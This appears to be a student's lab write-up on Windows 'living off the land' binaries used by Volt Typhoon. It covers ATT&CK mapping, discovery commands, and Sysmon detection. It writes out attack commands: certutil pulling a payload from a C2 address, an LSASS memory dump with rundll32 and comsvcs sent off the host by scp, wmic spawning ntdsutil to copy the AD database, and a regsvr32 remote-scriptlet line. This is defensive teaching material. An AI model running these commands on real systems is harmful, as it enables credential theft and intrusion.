## Overview

The main Outcomes of this lab is to:

- Identify Living Off the Land Binaries from real-world threat intelligence advisories
- Execute common LOLBins on a Windows system and capture their output
- Interpret LOLBin output and explain what each data field reveals to an attacker
- Map LOLBin abuse techniques to the MITRE ATT&CK framework
- Detect LOLBin abuse through Windows event logs and command-line monitoring
- Document LOLBin capabilities in a structured threat intelligence format


## LOLBins Identified in Volt Typhoon Living-off-the-Land Advisories

**Sources:**
1. [NSA/CISA/FBI/ACSC/CCCS/NCSC-NZ/NCSC-UK, *People's Republic of China State-Sponsored Cyber Actor Living off the Land to Evade Detection*, June 2023 (U/OO/156893-23 | PP-23-1143)](https://media.defense.gov/2023/May/24/2003229517/-1/-1/0/CSA_Living_off_the_Land.PDF)
2. [CISA/NSA/FBI/ACSC/CCCS/NCSC-NZ/NCSC-UK, *PRC State-Sponsored Actors Compromise and Maintain Persistent Access to U.S. Critical Infrastructure*, ACSC, first published 8 Feb 2024](https://www.cyber.gov.au/about-us/view-all-content/alerts-and-advisories/prc-state-sponsored-actors-compromise-and-maintain-persistent-access-us-critical-infrastructure)

## LOLBins Table
| # | Binary | Legitimate Function | Observed Abuse | ATT&CK ID(s) | CSA-1 Cite | CSA-2 Cite |
|---|---|---|---|---|---|---|
| 1 | **wmic.exe** | CLI front end for WMI; queries/manages system config, hardware, processes. | Spawns `ntdsutil` via `wmic process call create` to dump the AD database; enumerates volumes/services for discovery. | **T1047** | p.5–6, `wmic process call create "ntdsutil..."` | "Credential Access" step 3 |
| 2 | **ntdsutil.exe** | Built-in AD maintenance utility for domain controllers. | Creates installation-media copy of `ntds.dit` + SYSTEM/SECURITY hives from a Volume Shadow Copy for offline cracking. | **T1003.003** | pp.6–8, full subsection | Table 13 |
| 3 | **vssadmin.exe** | Manages Volume Shadow Copy Service (VSS) for backups. | `vssadmin create shadow /for=C:` bypasses the file lock on live `ntds.dit`. | **T1006** | p.6, `vssadmin create shadow /for=C:` | "Credential Access"; Table 11 (not in tool grid) |
| 4 | **netsh.exe** | Native network config shell; manages firewall/interfaces. | `netsh interface portproxy add v4tov4` creates a stealth port-forward backdoor. | **T1090.001**, **T1112** | pp.8–9, portproxy add example | "Command and Control" (PRTG pivot) |
| 5 | **PowerShell** | Native scripting/automation shell. | `Get-EventLog security -instanceid 4624` to find successful logons; also runs FRP proxies. | **T1059.001** | p.10, `Get-EventLog` example | Table 2 (console history); Table 3 (`logins.ps1`) |
| 6 | **reg.exe** | Native registry editor CLI. | `reg query` for stored remote-access creds; `reg save hklm\sam` to dump SAM. | **T1012**, **T1003.002** | p.12, `reg save hklm\sam ss.dat` | Tool grid only, no example |
| 7 | **cmd.exe** | Native command interpreter/shell. | Wraps nearly every other command; redirects output to disguise activity. | **T1059.003** | p.5, tagged `[T1059.003]` | Table 8; tool grid |
| 8 | **net.exe** | Manages users, groups, shares, connections. | `net localgroup administrators`, `net group "Domain Admins" /dom` for privilege enumeration. | **T1069.002**, **T1087.001** | p.11, enumeration list | "net user and quser for user account information" |
| 9 | **tasklist.exe** | Native process-listing tool. | `tasklist /v` for detailed process listing. | **T1057** | p.11, enumeration list | `tasklist /v` → `taskkill /f /im rdpservice.exe` |
| 10 | **whoami.exe** | Displays current user/domain/SID/privileges. | Confirms account/privilege level post-lateral-movement. | **T1033** | pp.11, 13, `wmic ... cmd /c whoami` | Tool grid; Table 13 |
| 11 | **netstat.exe** | Lists active TCP/UDP connections. | `netstat -ano` to identify other compromised hosts. | **T1049** | p.11, enumeration list | Table 2, incl. actor's typo `netstta -ano` |
| 12 | **ping.exe** | Native ICMP echo/reachability test. | `ping -n 1 <IP>` for internal network mapping. | **T1016.001** | p.13, `ping –a –n 1 <IP>` | Table 2; "Discovery" narrative |


## Questions

**Which LOLBin appears in both advisories?**

A majority of all of the LOLBins I found appear somewhere in both. I was able to find 26 different LOLBins. 

There were 11 that had command examples in both, that being wmic, ntdsutil, netsh, PowerShell, net, cmd.exe, tasklist, whoami, netstat, ping, and ipconfig

There were 8 that had Real commands in CSA fro m 2023 only but were name dropped in the second source those binaries being: vssadmin, reg.exe, dnscmd, ldifde, make cab, wevtutil, systeminfo, and xcopy

In the first source I was able to find 3 that werent mentioned in the second source those being arp, curl, and pcwrun
In both sources 2 only had a name drop and I was not able to find any command example anywhere, those two being certutil and nltest

There was only one that I was able to find in the second source and not the first, that binary is quser

**Why do state-sponsored actors prefer LOLBins over custom malware?**

LOLBins are legitimate pre installed system tools that allow state sponsored actors to hide their activity inside of a normal computers traffic. It is a lot harder to detect, the LOLBins are already there on the system and by using built in tools they can save time because they do not need to build custom malware that probably would just be blocked anyways.

**What is the "living off the land" naming convention based on?**

From what I have gathered it is based on the survivalist concept of relying entirely on the local environment and available resources for the ability to survive rather than depending on external supply lines.

## Discovery and Reconnaissance LOLBin Execution

**The Follow 8 commands are some Discovery and Reconnaissance commands that Volt  Typhoon used to gain lateral movement throughout a network.**

**Command:** systeminfo

**Binary:** systeminfo.exe

**MITRE ATT&CK ID and Technique Name:** T1082 System Information DIscovery

**Photo Evidence:**

<img width="1246" height="1088" alt="image" src="https://github.com/user-attachments/assets/cd63a0f2-ae65-4fa0-a15a-747cb74cab1e" />

**What it reveals to a threat actor:** Systeminfo reveals a bunch of host configuration data and even security vulnerabilities that a hacker could use. They would use this information to map out the system, it would show the exact OS version and build, bios version, total ram, system architecture,hostname, along with what the network or domain infrastructure looks like.



***



**Command:** tasklist /v

**Binary:** tasklist.exe

**MITRE ATT&CK ID and Technique Name:** T1057 Process Discovery, T1007 System Service Discovery

**Photo Evidence:**

<img width="1234" height="886" alt="image" src="https://github.com/user-attachments/assets/e4c54e3e-7522-490d-a98b-fffb0200bcc2" />


**What it reveals to a threat actor:** Using tasklist /v provides the hacker with real time visibility into every running process which user is running it and active window titles. It allows them to see what the security software is, like windows defender or another one. It shows which account owns each process, it also shows which applications are open from the Window Title column, and potentially exploitable and vulnerable third party apps.
**My Notes:** The /v stands for verbose.



***






**Command:** whoami

**Binary:** whoami.exe

**MITRE ATT&CK ID and Technique Name:** T1033 System Owner/User Discovery

**Photo Evidence:**

<img width="649" height="374" alt="image" src="https://github.com/user-attachments/assets/f4515dfd-14fe-49cf-a027-507c12d9e98f" />

**What it reveals to a threat actor:** This is one of the most basic that a hacker could run but it is important nonetheless, it allows them to see what their current permissions and identity is on the machine. It shows the current domain/computer name and user name, like what we saw in the previous lab with desktop-64la2ve\champuser compared to NT AUTHORITY\SYSTEM, this would allow the hacker to plan the next steps, like if they need to get elevated privileges or if they already have elevated privileges.






***



















**Command:** netstat -ano

**Binary:** netstat.exe

**MITRE ATT&CK ID and Technique Name:** T1049 System Network Connections Discovery

**Photo Evidence:**

<img width="1139" height="1386" alt="image" src="https://github.com/user-attachments/assets/32bbe46a-9c74-46d4-b1ec-64ef5af197b4" />

**What it reveals to a threat actor:** This one is very powerful for hackers, it shows every active network connection, listening port, and the PID that is on the machine. It tells them exactly who the machine is talking to, what services are exposed to the outside world and potentially how to move deeper into the network.
**My Notes:** -a displays all active connections and listening ports, -n displays the addresses and port numbers, -o displays the PID associated with each connection.


***

**Command:** ping -n 1 <IP address>

**Binary:** ping.exe

**MITRE ATT&CK ID and Technique Name:** T1018 Remote System Discovery

**Photo Evidence:**

<img width="1151" height="655" alt="image" src="https://github.com/user-attachments/assets/71660126-080c-408f-9d69-7af2992db530" />

**What it reveals to a threat actor:** This command allows hackers to verify host availability and test network connectivity while keeping their footprint as small as possible, instead of a normal ping command the -n 1 flag forces the system to send only one packet, the hacker can use a interesting IP from netstat -ano and can send a single packet to see if it is a live target, this is a good way for lateral movement. If the hacker wants to verify that the machine has direct unrestricted access to the internet they could ping 8.8.8.8 which is googles public dns server.













***






**Command:** net group "Domain Admins" /dom  (and net localgroup administrators)

**Binary:** net.exe

**MITRE ATT&CK ID and Technique Name:** T1069.001 Permissions Group Discovery: Local Groups, T1069.002 Permissions Group Discovery: Domain Groups


**Photo Evidence:**

<img width="1267" height="775" alt="image" src="https://github.com/user-attachments/assets/7b9af6d1-1e30-4f8d-8111-2c642d6e1071" />

**What it reveals to a threat actor:** This reveals every user account that holds administrative privileges within an Active Directory network. It basically creates a hit list of who the attacker should be targeting. While this command did not provide that information on this machine because it was not associated with a Domain it still informed us that the computer is in the WORKGROUP. Running instead “net localgroup administrators” on a machine that is not on a domain will show all administrator accounts on the machine.




***


**Command:** Curl ip-api.com/json/

**Binary:** curl.exe

**MITRE ATT&CK ID and Technique Name:** T1016 System Network Configuration

**Photo Evidence:**

<img width="1232" height="414" alt="image" src="https://github.com/user-attachments/assets/5d2a24f8-37e2-4a7a-87c3-b0971ca48879" />

**What it reveals to a threat actor:** Running “Curl ip-api.com/json/”  command from a hackers perspective would allow them to find the external IP and geolocation. ip-api.com is a free IP geolocation service and querying it outputs a JSON block containing the compromised systems public data. The biggest issue I found for hackers is running a curl request that hits a public IP gets flags by automatically security tools. 




***



**Command:** Ipconfig /all

**Binary:** ipconfig.exe

**MITRE ATT&CK ID and Technique Name:** T1016 System Network Configuration

**Photo Evidence:**

<img width="1242" height="886" alt="image" src="https://github.com/user-attachments/assets/bc303837-0e47-4cc3-9486-14b950e9767f" />

**What it reveals to a threat actor:** If a hacker used this command it would provide them with so much information about the machine's network environment, like the internal IP address and the subnet mask, this would allow them to find other machines by pinging other computers that might have a neighboring IP. It also tells you the DNS, and DHCP server, this is like the big jewels of the network if a hacker targets those they could gain access to even more machines.

## Questions

**Which binary revealed the most useful information for lateral movement?**

I believe that “netstat -ano” would provide the most useful information for lateral movement because it shows what active connections the machine currently has which the hacker can then target those machines to get deeper into the network.

**Which binary's output would be most suspicious to a defender?**

Seeing the command “Curl [ip-api.com/json](http://ip-api.com/json)” being run on any machine I would find to be highly suspicious if I was a defender because the average user would not use the command line to find their public IP and the average user would not need that information to begin with.

**Why might a threat actor use wmic.exe instead of PowerShell for system queries?**

Powershell relies on Script Block Logging where every single command, string, or script block that is executed in Powershell and is captured word for word in Windows Event Log. wmic.exe does not feed into script block logging which allows a threat actor to fly more under the radar. This is actually why on Windows 11 Versions 24H2 and later the wmic.exe binary has been completely removed from the operating system and is not an option Feature on Demand either.

## Execution, Download, and Defense Evasion 

**Command:** certutil -urlcache -split -f http://10.0.17.36:7000/missing.exe C:\temp\missing.exe (to pull from c2 server)

**Binary:** certutil.exe

**MITRE ATT&CK ID and Technique Name:** T1105 Ingress Tool Transfer, T1036.005 Masquerading: Match Legitimate Name or Location

**Photo Evidence:**


<img width="1332" height="955" alt="image" src="https://github.com/user-attachments/assets/f95dfd9d-15a1-4383-a892-0b7cfd3abaee" />


**How it evades detection:** Cetutil is a signed microsoft native binary that comes on every Windows install and is trusted by default in most application allowlisting policies. Using it to fetch a file over Http means there is no new downloader tool that ever touches the disk, the network request comes from a process and nothing flags as suspicious on its own. By me also renaming the payload from missing.exe to Vulnerable.exe during the drop adds a second layer of evasion, filename and path based detection rules key off known bad names so dropping it under a different name at the destination slides by without needing a new binary at all.
**My Notes:** -urlcache -- uses certutil's URL cache function to fetch a remote file. -split -- splits the download into chunks, this is required for larger files. -f -- forces overwriting if the destination file is already in use. In this I actually ran it a second time to the Vulnerable Service path to automatically put missing.exe, the payload that I used previously to gain access to the machine from the c2 server into the Vulnerable Service Folder like before but automatically put it inside that folder and renamed it at the same time. 

***

**Command:** rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <LSASS PID> C:\temp\lsass.dmp full

**Binary:** rundll32.exe

**MITRE ATT&CK ID and Technique Name:** T1003.001 OS Credential Dumping: LSASS Memory, T1218.011 

**Photo Evidence:**

<img width="1286" height="1202" alt="image" src="https://github.com/user-attachments/assets/ea1b43f9-3e90-4075-ac5b-f7000457d384" />


**How it evades detection:**  Using a signed loader like rundll32.exe to run comsvcs.dll which is a signed Windows DLL, so nothing suspicious is really happening from an antivirus perspective. Tools that allowlist is based on the calling process rather than the full argument string will pass this straight through. 
**My Notes:** Comsvcs.dll  is a legitimate DLL that contains the MiniDump export which is normally used for process crash dump. MiniiDump the specific export function being invoked. <LSASS PID> this is the process ID of lsass.exe, i obtained it from running tasklist. Full -- dump type flag, it requests a complete memory dump that contains credential material as seen below. Ran sudo systemctl start ssh on kali and scp C:\users\champuser\downloads\lsass.dmp champuser@10.0.17.36:/home/champuser on Windows to get the lsass.dmp file from windows to kali to view.

***

**Command:** C:\Windows\System32\pcwrun.exe C:\temp\Win.exe

**Binary:** pcwrun.exe

**MITRE ATT&CK ID and Technique Name:** T1218 System Binary Proxy Execution

**Photo Evidence:**

<img width="1237" height="1335" alt="image" src="https://github.com/user-attachments/assets/66a66ded-fb59-49ae-a250-886660fa1239" />


**How it evades detection:** Pcwrun.exe is the Program Compatibility Assistant which is a trusted and signed Microsoft binary that most security tools don't target because it exists to help legacy programs run correctly. By handing it the payload as an argument, the malicious executable launches as a child of a trusted parent process which defeats security controls that base their trust decisions on the parent process reputation rather than inspecting what thing is actually being executed.
**My Notes:** Program Compatibility Wizard or pcwrun.exe simply takes the target executables path as its argument and launches it under a trusted signed parent process.

***

**Command:** wmic process call create "ntdsutil \"ac i ntds\" ifm \"create full C:\Windows\Temp\pro" (intended for Windows Server) wmic.exe process call create "C:\temp\update.exe" (what was actually used)

**Binary:** wmic.exe

**MITRE ATT&CK ID and Technique Name:** T1047 Windows management Instrumentation, T1003.003 OS Credential Dumping: NTDS (for what its used to invoke)

**Photo Evidence:**

<img width="1247" height="1123" alt="image" src="https://github.com/user-attachments/assets/e787b377-234d-4c86-92a4-d5ec7773a9c7" />


**How it evades detection:**  WMIC is a native Windows management utility that is present on every machine as is used for legitimate remote administration so authenticated WMIC calls generally don't trigger alerts on their own. By spawning ntdsutil or update.exe as a child process means the actual credential theft tool never appears as a standalone suspicious process launch, it would show up nested under WMIC/WmiPrvSE.exe this blends into ordinary management traffic instead of standing out as a new executable.
**My Notes:** process call create is a WMIC verb that spawns a new process. "ntdsutil ..." -- the full command line to execute and passes as a single quoted argument. \"ac i ntds\" -- escaped inner quotes for ntdsutil's activated instance ntds but in short form. Ifm -- install from media, this tells ntdsutil to create a portable AD database copy. \"create full C:\Windows\Temp\pro -- this is the destination path for the copied files. I could not use this exact one because it is intended for windows server. Instead I used wmic.exe process call create "C:\temp\update.exe".

**Command:** powershell.exe start-process -filepath C:\temp\<filename>.bat -windowstyle Hidden

**Binary:** powershell.exe

**MITRE ATT&CK ID and Technique Name:** T1059.001 Command and scripting Interpreter: Powershell, T1564.003 Hide Artifacts Hidden Window

**Photo Evidence:**

<img width="1458" height="500" alt="image" src="https://github.com/user-attachments/assets/041a2c81-b2cd-4583-80ed-2a467594d7fb" />


**How it evades detection:**  Powershell is native to windows and because of that it is obviously used by administrators and often exempted or under monitored in smaller environments, so its presence in process logs rarely raises suspicion by itself. The -windowstyle Hidden flag is an interesting flag I found that suppresses the console windows which means a logged on user sees no visual indication that anything ran, this gets pass detection that relies on human noticing unusual activity on the desktop. It does not reveal too much to the threat actor other than but it does allow them to run malicious scripts.
**My Notes:** start-process -- launches a new process. -filepath -- specifies the executable or script to run. -windowstyle Hidden -- this suppresses the console window so the user sees no visible indication that it ran.





**Command:** cmd.exe /C "wmic path win32_logicaldisk get caption,filesystem,freespace,size,volumename"

**Binary:** cmd.exe

**MITRE ATT&CK ID and Technique Name:** T1059.003 Command and Scripting Interpreter: Windows Command Shell

**Photo Evidence:**

<img width="1198" height="172" alt="image" src="https://github.com/user-attachments/assets/347282a7-c171-42f2-b8b6-2e184e110813" />

**How it evades detection:**  Cmd.exe is the default shell of windows which is used constantly to invoke legitimate scripts, scheduled tasks, and login processes. The /C flag runs the given command and exits immediately, minimizing the process's lifetime and reducing the window in which an Endpoint detection and Response product might catch it mid execution while wrapping the WMIC call inside it makes the whole thing look like every single ordinary shell invocation rather than a distinct discovery action. This specifically reveals different information about drives on the machine, this could be useful for a hacker on where to look for files that they might have access or can exploit in another way.
**My Notes:** /C -- carries out the quoted command string, then terminates. Everything that is inside the quotes is the actual command being wrapped and executed through the shell.

## Questions

**Which LOLBin can download files without triggering typical firewall alerts?**
The one that I used and tested what certutil, but you can also use curl.exe, bitsadmin.exe, and powershell through cmdlets like Invoke-WebRequest. These are native binaries so they will not trigger typical firewall alerts from what I have gathered.

**How can regsvr32.exe execute code without writing files to disk?**
It uses a legitimate Windows Script Component runtime scrobj.dll that regsvr32.exe loads, running a command like “regsvr32.exe /s /n /u /i:http://example.com/file.sct scrobj.dll” the /i<url> basically tells regsvr32 to pull the registration script from a location, it does not have to be a local file it can also be a remote url, then the .sct file is the xml that contains embedded VBScript or JScript which then crobj.dll interprets and executes in memory so nothing is ever written to the disk. /s tells regsvr32 to run in silent mode so no pop ups appear, /n it skips calling DllRegisterServer, and /u normally means unregister but because it is paired with /i:<url> it forces regsvr32 to invoke the DllInstall export of scrobj.dll with the /i data passed as a parameter


**Why is msbuild.exe dangerous in environments with .NET installed?**
Its similar to regsvr32 in the sense that it allows for the ability to run malware in memory so there are no files created, it uses inline tasks to perform this. It is also signed by Microsoft which means most of the time it is trust and allowlisted, I also found that you can actually run a powershell instance inside of msbuild, which is dangerous because if a defender is looking for a powershell instance they wont find it because it is running from msbuild instead.



## Detection

As seen below I set up and configured [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) to use the XML configuration file from SwiftOnSecurity as a default configuration on what to log

**Command ran:** while inside of the [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) folder that I downloaded from their website I put [SwiftOnSecurity](https://github.com/SwiftOnSecurity/sysmon-config) .xml file inside of that folder and than ran

.\sysmon.exe -i sysmonconfig-export.xml

This set up the configuration using SwiftOnSecurity's configuration file.


<img width="1025" height="451" alt="image" src="https://github.com/user-attachments/assets/ec444cfd-f030-48c0-aafd-d5f3075103b0" />



Below is 5  LOLBins that I executed and detected through Event Viewer using Sysmon


**Command ran:** cmd.exe /C "wmic path win32_logicaldisk get caption,filesystem,freespace,size,volumename" 

<img width="1397" height="1046" alt="image" src="https://github.com/user-attachments/assets/f6b4ffea-1406-4adb-bc44-7133c37fb445" />

**Command ran:** wmic.exe process call create "C:\temp\update.exe" 

<img width="899" height="918" alt="image" src="https://github.com/user-attachments/assets/f6593add-9acd-4ccf-a538-1e5cccc30ee7" />

**Command ran:** certutil -urlcache -split -f http://10.0.17.36:700/missing.exe C:\temp\missing.exe

<img width="933" height="942" alt="image" src="https://github.com/user-attachments/assets/a5366d51-3a28-4f4d-8bf1-5cd38e0a486d" />

**Command ran:** powershell.exe start-process -filepath C:\temp\missing.exe -windowstyle Hidden 

<img width="925" height="930" alt="image" src="https://github.com/user-attachments/assets/2c6ee24a-19b2-414c-b82c-8fad24ead84c" />

**Command ran:** netstat -ano
<img width="925" height="960" alt="image" src="https://github.com/user-attachments/assets/5aa6fec2-225c-4756-b014-b2d2675315bd" />

Here is a Threat Report that I made
[ThreatReport.pdf](https://github.com/user-attachments/files/32207899/ThreatReport.pdf)

## Questions

**Which LOLBin would be hardest to detect with standard logging?**

I think that “wmic.exe process call create "C:\temp\update.exe"” would potentially be the hardest to detect with standard logging because normal logging looks at who launched who, wmic logs the new process as being launched by WmiProvSE not wmic.exe and WmiPrvSE launches things all the time for normal reason which allows the malicious program to go unnoticed.

**What is the trade-off between blocking LOLBin execution and breaking legitimate system functionality?**

It keeps your systems safe from hackers but the downside is that administrators also do not have access to tools, diagnostic scripts, and software updates that rely heavily on the binaries that I have previously talked about. In my opinion, blocking all LOLBin executions is not the smartest because there are ways of catching these malicious uses of binaries, When I was testing I had to physically turn off all protection just to see what would happen because Windows defender automatically stopped the execution of most commands I ran. Allowing administrators to use these compared to not allowing anyone too, I see more pros than cons.

**How would you prioritize which LOLBins to monitor first?**

I would first monitor the ones that make no real sense to be running on a daily basis, like certutil or netstat, I would rather my system flag these one off commands and then I allow these commands to be run for one off needs, this would most likely force hackers to want to use a select number of less monitored but still monitored LOLBins like powershell.exe, where then if the binary was used in an unfamiliar way it would get flagged for administrators to look at and investigate further..

## Notes

Below are my notes that I took while doing this lab, it includes LOLBin Identifications, the Discovery and Reconnaissance, and Detection, as well as the full report, it is a little messy but that is what I did before formatting it to github, I am thinking of better solutions but for now this is what I did.
 
[Notes.pdf](https://github.com/user-attachments/files/32209548/Notes.pdf)


